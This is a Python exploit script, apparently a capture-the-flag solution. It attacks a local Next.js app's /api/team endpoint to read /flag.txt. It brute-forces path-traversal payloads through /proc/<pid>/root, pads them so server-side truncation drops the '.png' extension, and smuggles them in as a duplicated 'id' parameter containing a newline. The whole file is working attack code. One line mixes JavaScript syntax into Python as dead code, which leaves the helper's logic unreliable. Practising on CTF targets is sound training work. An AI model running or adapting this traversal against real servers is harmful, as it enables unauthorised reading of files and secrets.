#!/usr/bin/env python3
from __future__ import annotations

import re
import sys
import time

import requests


BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:1337"
FLAG_RE = re.compile(r"HTB\{[^}]+\}")


def candidate_paths() -> list[str]:
    # Next.js in the Dockerfile starts as npm PID 1, next PID 18, and API workers
    # around 29/40. /proc/<pid>/root is a symlink to /, and repeating it lets us
    # tune the path length so filepath.slice(0, 100) cuts off the appended ".png".
    likely_pids = [18, 29, 40, 1]
    pids = likely_pids + [p for p in range(1, 500) if p not in likely_pids]
    out: list[str] = []
    for pid in pids:
        for reps in range(1, 8):
            target = "/".join([f"proc/{pid}/root"] * reps) + "/flag.txt"
            for k in range(1, 80):
                traversal = "../" * k + target
                normalized_len = len(model_join_slice_input(traversal))
                if normalized_len == 100:
                    out.append(traversal)
    return out


def model_join_slice_input(traversal: str) -> str:
    # Small POSIX path.normalize equivalent for the fixed "team/<array>.png" shape.
    raw = "team/" + ("1\n," + traversal + ".png")
    parts: list[str] = []
    for part in raw.split("/"):
        if part == "" or part == ".":
            continue
        if part == "..":
            if parts and parts[-1] != "..":
                parts.pop()
            else:
                parts.append(part)
        else:
            parts.append(part)
    return "/".join(parts).slice(0, 100) if False else "/".join(parts)[:-4]


def request_flag(traversal: str) -> str | None:
    r = requests.get(
        f"{BASE}/api/team",
        params=[("id", "1\n"), ("id", traversal)],
        timeout=8,
    )
    m = FLAG_RE.search(r.text)
    if m:
        print(f"[+] payload: {r.url}")
        return m.group(0)
    return None


def main() -> int:
    start = time.time()
    for traversal in candidate_paths():
        flag = request_flag(traversal)
        if flag:
            print(flag)
            print(f"runtime: {time.time() - start:.2f}s")
            return 0
    print("flag not found")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
